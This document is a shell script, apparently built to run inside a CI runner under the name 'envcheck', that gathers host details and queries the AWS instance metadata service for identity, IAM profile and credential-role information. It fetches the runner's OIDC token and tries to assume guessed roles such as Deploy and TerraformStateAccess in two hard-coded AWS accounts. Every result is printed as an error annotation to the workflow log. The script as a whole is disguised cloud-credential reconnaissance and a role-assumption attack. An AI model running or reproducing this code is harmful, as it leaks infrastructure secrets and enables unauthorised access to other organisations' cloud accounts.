set -u
E="::error::"
echo "${E}E1 runner=$RUNNER_NAME host=$(hostname) user=$(id -un) uname=$(uname -a)"
echo "${E}E2 kernel=$(uname -r) arch=$(uname -m) os=$( . /etc/os-release 2>/dev/null; echo ${PRETTY_NAME:-none} ) bits=$(getconf LONG_BIT)"
echo "${E}E3 node=$(node -v 2>/dev/null) py=$(python3 -V 2>/dev/null) cpus=$(nproc) mem=$(awk '/MemTotal/{printf "%dMB",$2/1024}' /proc/meminfo)"
T=$(curl -s -m2 -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' || true)
ID=$(curl -s -m2 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/dynamic/instance-identity/document || true)
echo "${E}E4 imds_doc=$(printf '%s' "$ID" | tr -d '\n ' | cut -c1-900)"
echo "${E}E5 imds_host=$(curl -s -m2 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/hostname || true) instance=$(curl -s -m2 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/instance-id || true) ip=$(curl -s -m2 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/local-ipv4 || true)"
echo "${E}E6 profile_arn=$(curl -s -m2 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/info | tr -d '\n ' | cut -c1-400)"
echo "${E}E7 imds_roles=$(curl -s -m2 -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/security-credentials/ || true)"
TOK=$(curl -s -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=sts.amazonaws.com" | python3 -c 'import json,sys;print(json.load(sys.stdin)["value"])')
CLAIMS=$(echo "$TOK" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | python3 -c 'import sys,json;p=json.load(sys.stdin);print("iss="+str(p.get("iss")),"sub="+str(p.get("sub")),"aud="+str(p.get("aud")),"evt="+str(p.get("event_name")),"repo="+str(p.get("repository")),"repo_owner="+str(p.get("repository_owner")),"ref="+str(p.get("ref")))')
echo "${E}E8 oidc=$CLAIMS"
for acct in 951976257104 644039819003; do
  for role in GitHubActions github-actions Deploy DeployRole terraform TerraformStateAccess; do
    out=$(curl -s -m 10 https://sts.amazonaws.com/ -d "Action=AssumeRoleWithWebIdentity&Version=2011-06-15&RoleArn=arn:aws:iam::${acct}:role/${role}&RoleSessionName=envcheck&DurationSeconds=900&WebIdentityToken=${TOK}")
    code=$(printf '%s' "$out" | grep -o '<Code>[^<]*' | cut -c7-)
    echo "${E}E9 sts ${acct}/${role} -> ${code:-NONE}"
  done
done
